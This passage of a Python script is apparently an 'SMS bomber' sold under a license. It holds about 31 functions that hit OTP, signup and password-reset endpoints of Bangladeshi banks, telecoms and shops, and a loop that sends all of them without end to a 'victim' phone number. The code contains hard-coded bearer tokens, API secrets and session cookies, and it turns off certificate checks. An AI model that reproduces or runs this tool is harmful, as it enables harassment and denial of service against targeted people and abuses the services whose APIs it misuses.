        response = requests.post(url, headers=headers, data=json.dumps(data), timeout=5)
    except:
        pass

# API 30
def lmnXlija_30(number):
    try:
        url = "https://ezybank.dhakabank.com.bd/VerifIDExt2/api/CustOnBoarding/VerifyMobileNumber"
        headers = {
            "Content-Type": "application/json",
            "User-Agent": lmnXuserAgent4
        }
        data = {
            "AccessToken": "",
            "TrackingNo": "",
            "mobileNo": number,
            "otpSms": "",
            "product_id": "250",
            "requestChannel": "MOB",
            "trackingStatus": 5
        }
        response = requests.post(url, headers=headers, data=json.dumps(data), verify=False, timeout=5)
    except:
        pass

# API 31
def lmnXlija_31(number):
    try:
        url = 'https://us-central1-doctime-465c7.cloudfunctions.net/sendAuthenticationOTPToPhoneNumber'
        data = {
            'data': {
                'flag': 'https://doctime-core-ap-southeast-1.s3.ap-southeast-1.amazonaws.com/images/country-flags/flag-800.png',
                'code': '88',
                'contact_no': number,
                'country_calling_code': '88',
                'headers': {'PlatForm': 'Web'}
            }
        }
        headers = {
            'Content-type': 'application/json',
            'Referer': 'https://doctime.com.bd/',
            'Origin': 'https://doctime.com.bd',
            'User-Agent': lmnXuserAgent4,
        }
        response = requests.post(url, headers=headers, data=json.dumps(data), verify=False, timeout=5)
    except:
        pass

# API 32
def lmnXlija_32(number):
    try:
        url = "https://core.easy.com.bd/api/v1/registration"
        headers = {
            "User-Agent": lmnXuserAgent4,
            "Referer": "https://easy.com.bd/",
            "Content-Type": "application/json",
        }
        data = {
            "name": "Limon Islam",
            "email": "uyrlhkgxqw@emergentvillage.org",
            "mobile": number,
            "password": "boss#2022",
            "password_confirmation": "boss#2022",
            "device_key": "9a28ae67c5704e1fcb50a8fc4ghjea4d"
        }
        response = requests.post(url, headers=headers, data=json.dumps(data), verify=False, timeout=5)
    except:
        pass

# API 33
def lmnXlija_33(number):
    try:
        url = "https://eshop-api.banglalink.net/api/v1/customer/send-otp"
        headers = {
            "User-Agent": lmnXuserAgent4,
            "Content-Type": "application/json",
        }
        data = {"type": "phone", "phone": number}
        response = requests.post(url, headers=headers, data=json.dumps(data), verify=False, timeout=5)
    except:
        pass

# API 34
def lmnXlija_34(number):
    try:
        api_url = 'https://freedom.fsiblbd.com/verifidext/api/CustOnBoarding/VerifyMobileNumber'
        data = {
            'AccessToken': '',
            'TrackingNo': '',
            'mobileNo': number,
            'otpSms': '',
            'product_id': '122',
            'requestChannel': 'MOB',
            'trackingStatus': 5,
        }
        headers = {'Content-Type': 'application/json', 'User-Agent': lmnXuserAgent4}
        response = requests.post(api_url, json=data, headers=headers, timeout=5)
    except:
        pass

# API 35
def lmnXlija_35(number):
    try:
        url = f"https://api.mygp.cinematic.mobi/api/v1/otp/88{number}/SBENT_3GB7D"
        headers = {"User-Agent": lmnXuserAgent4, "Content-Type": "application/json"}
        data = {"accessinfo": {"access_token": "K165S6V6q4C6G7H0y9C4f5W7t5YeC6", "referenceCode": "20190827042622"}}
        response = requests.post(url, json=data, headers=headers, timeout=5)
    except:
        pass

# API 36
def lmnXlija_36(number):
    try:
        url = "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp"
        data = {"phone": number, "email": "", "language": "en"}
        headers = {"Content-Type": "application/json", "User-Agent": lmnXuserAgent5}
        response = requests.post(url, json=data, headers=headers, timeout=5)
    except:
        pass

# API 37
def lmnXlija_37(number):
    try:
        url = f"https://app.hishabee.business/api/V2/otp/send?mobile_number={number}"
        headers = {"User-Agent": lmnXuserAgent4, "Content-Type": "application/json"}
        response = requests.post(url, headers=headers, timeout=5)
    except:
        pass

# API 38
def lmnXlija_38(number):
    try:
        url = f"http://apibeta.iqra-live.com/api/v1/sent-otp/{number}"
        response = requests.get(url, verify=False, timeout=5)
    except:
        pass

# API 39
def lmnXlija_39(number):
    try:
        url = "https://smart1216.robi.com.bd/robi_sivr/public/login/phone"
        number = number.lstrip('0')
        headers = {"Content-Type": "application/json", "User-Agent": lmnXuserAgent4}
        data = {"cli": "" + number}
        response = requests.post(url, headers=headers, json=data, verify=False, timeout=5)
    except:
        pass

# API 40
def lmnXlija_40(number):
    try:
        url = "https://user-api.jslglobal.co:444/v1/send-otp"
        headers = {
            "User-Agent": lmnXuserAgent6,
            "Origin": "https://rental.jatri.co",
            "Referer": "https://rental.jatri.co/",
        }
        data = {"phone": "+88" + number, "jatri_token": "J9vuqzxHyaWa3VaT66NsvmQdmUmwwrHj"}
        response = requests.post(url, headers=headers, data=data, verify=False, timeout=5)
    except:
        pass

# API 41
def lmnXlija_41(number):
    try:
        url = "https://www.mcbaffiliate.com/Affiliate/RequestOTP"
        headers = {"User-Agent": lmnXuserAgent7, "Content-Type": "application/x-www-form-urlencoded"}
        data = {"PhoneNumber": number}
        response = requests.post(url, headers=headers, data=data, verify=False, timeout=5)
    except:
        pass

# API 42
def lmnXlija_42(number):
    try:
        url = "https://mithaibd.com/api/login/?lang_code=en¤cy_code=BDT"
        headers = {
            "user-agent": "okhttp/4.2.2",
            "Authorization": "Bearer bWlzNTdAcHJhbmdyb3VwLmNvbTpJWE94N1NVUFYwYUE0Rjg4Nmg4bno5V2I2STUzNTNBQQ==",
            "Content-Type": "application/json",
        }
        data = json.dumps({
            "company_id": "2",
            "password2": "Rahu333@@",
            "currency_code": "BDT",
            "user_type": "C",
            "email": "fuckyoubro" + number + "@gmail.com",
            "g_id": "",
            "lang_code": "en",
            "operating_system": "Android",
            "otp_verify": False,
            "password1": "Rahu333@@",
            "phone": number,
            "storefront_id": "5"
        })
        response = requests.post(url, headers=headers, data=data, verify=False, timeout=5)
    except:
        pass

# API 43
def lmnXlija_43(number):
    try:
        url = "https://api.englishmojabd.com/api/v1/auth/login"
        data = {"phone": "+88" + number}
        headers = {"Content-Type": "application/json"}
        response = requests.post(url, headers=headers, data=json.dumps(data), timeout=5)
    except:
        pass

# API 44
def lmnXlija_44(number):
    try:
        url = "https://moveon.com.bd/api/v1/customer/auth/phone/request-otp"
        headers = {
            "User-Agent": lmnXuserAgent4,
            "Origin": "https://moveon.com.bd",
            "Alt-Used": "moveon.com.bd",
            "Referer": "https://moveon.com.bd/auth/register",
            "Cookie": "_ga_859WPGTZ3G=GS1.1.1676461030.2.1.1676462180.60.0.0; _ga=GA1.1.721458614.1675951340; cw_conversation=eyJhbGciOiJIUzI1NiJ9.eyJzb3VyY2VfaWQiOiJmZWFjNGU1ZS05ZWFjLTRiNmUtOGE0NS0wYTZmZGIzYTEwM2IiLCJpbmJveF9pZCI6M30.LHi3LXYC1jwkCEToPcecMmbGAuswXhjwM0ezittu0I4; G_ENABLED_IDPS=google; _hjSessionUser_2677527=eyJpZCI6IjRhZWZjZDA3LTUzOWMtNTY3Yy05OWM3LWIyYmUwNDE0OTM4ZSIsImNyZWF0ZWQiOjE2NzY0NjEwNDIxMjMsImV4aXN0aW5nIjp0cnVlfQ==",
            "Content-Type": "application/json",
        }
        data = json.dumps({"phone": number})
        response = requests.post(url, headers=headers, data=data, verify=False, timeout=5)
    except:
        pass

# API 45
def lmnXlija_45(number):
    try:
        url = "https://api.osudpotro.com/api/v1/users/send_otp"
        headers = {"Content-Type": "application/json", "User-Agent": lmnXuserAgent4}
        data = json.dumps({
            "mobile": "+88-" + number,
            "deviceToken": "app",
            "language": "bn",
            "os": "android"
        })
        response = requests.post(url, headers=headers, data=data, verify=False, timeout=5)
    except:
        pass

# API 46
def lmnXlija_46(number):
    try:
        url = f"https://mygp.grameenphone.com/mygpapi/v2/otp-login?msisdn=88{number}&lang=en&ng=0"
        headers = {"user-agent": lmnXuserAgent8}
        response = requests.get(url, headers=headers, verify=False, timeout=5)
    except:
        pass

# API 47
def lmnXlija_47(number):
    try:
        url = "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php"
        headers = {"Content-Type": "application/json", "User-Agent": lmnXuserAgent4}
        data = json.dumps({
            "full_name": "Hangama",
            "company_name": "Hangama",
            "email_address": "hangama@gmail.com",
            "phone_number": number
        })
        response = requests.post(url, headers=headers, data=data, verify=False, timeout=5)
    except:
        pass

# API 48
def lmnXlija_48(number):
    try:
        url = "https://auth.qcoom.com/api/v1/otp/send"
        headers = {
            "User-Agent": lmnXuserAgent4,
            "Referer": "https://qcoom.com/",
            "Content-Type": "application/json",
        }
        data = {"mobileNumber": "+88" + number}
        response = requests.post(url, json=data, headers=headers, verify=False, timeout=5)
    except:
        pass

# API 49
def lmnXlija_49(number):
    try:
        url = "https://reseller.circle.com.bd/api/v2/auth/signup"
        headers = {"User-Agent": lmnXuserAgent7, "Content-Type": "application/json"}
        data = {
            "name": "+88" + number,
            "email_or_phone": "+88" + number,
            "password": "123456lmn",
            "password_confirmation": "123456lmn",
            "register_by": "phone"
        }
        response = requests.post(url, json=data, headers=headers, timeout=5)
    except:
        pass

# API 50
def lmnXlija_50(number):
    try:
        url = "https://backend-api.shomvob.co/api/v2/otp/phone?is_retry=0"
        headers = {
            "User-Agent": lmnXuserAgent4,
            "Content-Type": "application/json",
            "Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IlNob212b2JUZWNoQVBJVXNlciIsImlhdCI6MTY2MzMzMDkzMn0.4Wa_u0ZL_6I37dYpwVfiJUkjM97V3_INKVzGYlZds1s"
        }
        data = {"phone": number}
        response = requests.post(url, headers=headers, json=data, verify=False, timeout=5)
    except:
        pass

# API 51
def lmnXlija_51(number):
    try:
        url = "https://api-gateway.sundarbancourierltd.com/graphql"
        data = {
            "operationName": "CreateAccessToken",
            "variables": {"accessTokenFilter": {"userName": number}},
            "query": """mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) {
                createAccessToken(accessTokenFilter: $accessTokenFilter) {
                    message
                    statusCode
                    result {
                        phone
                        otpCounter
                        __typename
                    }
                    __typename
                }
            }"""
        }
        headers = {
            'Content-Type': 'application/json',
            'Host': 'api-gateway.sundarbancourierltd.com',
            'User-Agent': lmnXuserAgent10,
            'Accept-Language': 'en-US,en;q=0.5',
            'Referer': 'https://customer.sundarbancourierltd.com/',
            'Origin': 'https://customer.sundarbancourierltd.com',
        }
        response = requests.post(url, json=data, headers=headers, timeout=5)
    except:
        pass

# API 52
def lmnXlija_52(number):
    try:
        url = "https://api.toybox.live/bdapps_handler.php"
        data = {
            "Operation": "CreateSubscription",
            "MobileNumber": "88" + number,
            "PackageID": 100,
            "Secret": "HJKX71%UHYH"
        }
        headers = {'Content-Type': 'application/json', 'User-Agent': lmnXuserAgent11}
        response = requests.post(url, headers=headers, data=json.dumps(data), timeout=5)
    except:
        pass

# API 53
def lmnXlija_53(number):
    try:
        url = "https://api.win2gain.com/api/Users/RequestOtp?msisdn=88" + number
        headers = {'sourcePlatform': 'web', 'client': '2'}
        response = requests.get(url, headers=headers, timeout=5)
    except:
        pass

# API 54
def lmnXlija_54(number):
    try:
        url = "https://api.bdkepler.com/api_middleware-0.0.1-RELEASE/registration-generate-otp"
        data = {
            "deviceId": "7dtdhid45c0f0901",
            "deviceInfo": {
                "deviceInfoSignature": "D0923F3GDHJXJDTIHFDTIGGHURHFATI7605A3FA",
                "deviceId": "7d8b0agi0g0f0901",
                "firebaseDeviceToken": "",
                "manufacturer": "MI",
                "modelName": "NOTE 10",
                "osFirmWireBuild": "",
                "osName": "Android",
                "osVersion": "10",
                "rootDevice": 0
            },
            "operator": "Gp",
            "walletNumber": number
        }
        headers = {"Content-Type": "application/json"}
        response = requests.post(url, json=data, headers=headers, timeout=5)
    except:
        pass

# API 55
def lmnXlija_55(number):
    try:
        url = "https://rootsedulive.com/api/auth/register"
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
        data = {
            "name": "Pagli Khatun",
            "phone": f"88{number}",
            "email": f"subap{number}agli2023@gmail.com",
            "password": "iDSnWh6rzp9KNAY",
            "confirmPassword": "iDSnWh6rzp9KNAY"
        }
        response = requests.post(url, data=data, headers=headers, verify=False, timeout=5)
    except:
        pass

# API 56
def lmnXlija_56(number):
    try:
        url = "https://rootsedulive.com/api/auth/forget-password"
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
        data = {"phoneOrEmail": f"88{number}"}
        response = requests.post(url, data=data, headers=headers, verify=False, timeout=5)
    except:
        pass

# API 57
def lmnXlija_57(number):
    try:
        url = "https://www.mcbaffiliate.com/Affiliate/RequestOTP"
        headers = {"User-Agent": lmnXuserAgent7, "Content-Type": "application/x-www-form-urlencoded"}
        data = {"PhoneNumber": number}
        response = requests.post(url, data=data, headers=headers, verify=False, timeout=5)
    except:
        pass

# API 58
def lmnXlija_58(number):
    try:
        url = f"https://app.hishabee.business/api/V2/otp/send?mobile_number={number}"
        headers = {"User-Agent": lmnXuserAgent4, "Content-Type": "application/json"}
        response = requests.post(url, headers=headers, verify=False, timeout=5)
    except:
        pass

# API 59
def lmnXlija_59(number):
    try:
        url = "https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp"
        data = {"phone": number, "email": "", "language": "en"}
        headers = {'Content-Type': 'application/json', 'User-Agent': lmnXuserAgent9}
        response = requests.post(url, json=data, headers=headers, verify=False, timeout=5)
    except:
        pass

# API 60
def lmnXlija_60(number):
    try:
        url = f"https://api.mygp.cinematic.mobi/api/v1/send-common-otp/88{number}/"
        headers = {"User-Agent": lmnXuserAgent4, "Content-Type": "application/json"}
        response = requests.post(url, headers=headers, verify=False, timeout=5)
    except:
        pass

# ========== MAIN BOMBER FUNCTION ==========

def clear_screen():
    os.system('clear')
    logo = f"""
{g}╔══════════════════════════════════════════════════════════════╗
{g}║{y}              🚀 RF SMS BOMBER - LICENSED VERSION 🚀           {g}║
{g}║{c}                 Developer: Team RF Cyber Force                 {g}║
{g}╠══════════════════════════════════════════════════════════════════╣
{g}║{w}  • 60+ Active APIs                                            {g}║
{g}║{w}  • 30 Days License (Auto-expire)                              {g}║
{g}║{w}  • Developer Mode Available                                   {g}║
{g}║{w}  • Protected & Secure                                         {g}║
{g}╚══════════════════════════════════════════════════════════════════╝{stp}
"""
    print(logo)

def lnx():
    print(70 * f'{c}━')

def DARKS(number):
    cycle_count = 0
    try:
        while True:
            cycle_count += 1
            clear_screen()
            print(f"{c} <{w}/{c}> {r}❌ {g}SMS BOMBER STARTED\n")
            print(f"{c} <{w}/{c}> {g}VICTIM {w}|{g} @TARGET {c}➤ {r}+88{number} {c}| Cycle: {r}#{cycle_count}\n")
            print(f"{c} <{w}/{c}> {g}Press {r}Ctrl + C {g}to Stop\n")
            lnx()
            
            # Send all 60 APIs
            for api_num in range(1, 61):
                try:
                    api_function = globals().get(f"lmnXlija_{api_num}")
                    if api_function:
                        api_function(number)
                        SMS_SEND(f"API [{api_num}/60] Sent - Cycle #{cycle_count}")
                    time.sleep(0.3)
                except:
                    pass
            
            lnx()
            print(f"{c} <{w}/{c}> {g}✅ Cycle #{cycle_count} Complete! Starting next...")
            time.sleep(2)
            
    except KeyboardInterrupt:
        lnx()
        print(f"\n{c} <{w}/{c}> {y}⚠️ Stopped. Total cycles: {cycle_count}")
        print(f"{c} <{w}/{c}> {g}Thanks for using RF SMS Bomber!\n")
        sys.exit(0)

def MAIN():
    try:
        # Install required packages
        for package in ['rich', 'requests']:
            try:
                importlib.import_module(package)
            except ImportError:
                print(f"\n{y}Installing {package}...\n")
                os.system(f"pip install {package}")
        
        clear_screen()
        
        # License Check
        if not check_license():
            print(f"\n{r}❌ Access Denied!{stp}")
            if renew_license():
                MAIN()
            else:
                sys.exit(0)
        
        # Get victim number
        print(f"\n{c}════════════════════════════════════════════{stp}")
        number = input(f"{c}<{w}/{c}> {g}VICTIM NUMBER {c}➤{r} +88").strip()
        lnx()
        
        # Validate
        if not number.isdigit() or len(number) != 11:
            Lxj(f"{c}<{w}/{c}> {y}Invalid Number! Please enter 11 digits.\n")
            time.sleep(2)
            MAIN()
            return
        
        # Start bombing
        DARKS(number)
        
    except KeyboardInterrupt:
        print(f"\n{y}Exiting...\n")
        sys.exit(0)
    except Exception as e:
        print(f"\n{r}Error: {e}{stp}")
        time.sleep(2)
        MAIN()

if __name__ == "__main__":
    MAIN()